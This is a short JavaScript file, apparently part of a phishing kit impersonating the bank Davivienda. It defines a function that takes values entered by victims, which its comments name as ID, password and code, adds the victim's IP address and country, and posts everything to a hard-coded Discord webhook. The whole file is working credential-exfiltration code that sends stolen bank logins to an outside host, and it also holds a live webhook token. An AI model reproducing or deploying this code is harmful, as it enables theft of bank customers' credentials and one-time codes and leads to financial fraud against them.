// webhook.js

const WEBHOOK_URL = "https://discord.com/api/webhooks/1460317705071755305/1UPvz-N24T5zVFFJCyh6XieFPn8iclTXFBkeyv6Qk2LAIeQ_JkyElBqMLc0As85fpAlg";

/**
 * Envía un mensaje al webhook de Discord con IP y país
 * @param {string} tipo - Tipo de dato (ej: "ID", "Contraseña", "Código", etc.)
 * @param {string} valor - Valor ingresado por el usuario
 * @returns {Promise}
 */
function enviarAlWebhook(tipo, valor) {
  return fetch("https://ipapi.co/json/")
    .then(res => res.json())
    .then(data => {
      const ip = data.ip || "IP desconocida";
      const pais = data.country_name || "País desconocido";
      const mensaje = `🔐Davivienda Foryflex:\n${tipo}: ${valor}\n🌐 IP: ${ip}\n🌎 País: ${pais}`;

      return fetch(WEBHOOK_URL, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ content: mensaje })
      });
    })
    .catch(() => {
      const mensaje = `🔐Davivienda Foryflex:\n${tipo}: ${valor}\n🌐 IP/Pais no disponible`;
      return fetch(WEBHOOK_URL, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ content: mensaje })
      });
    });
}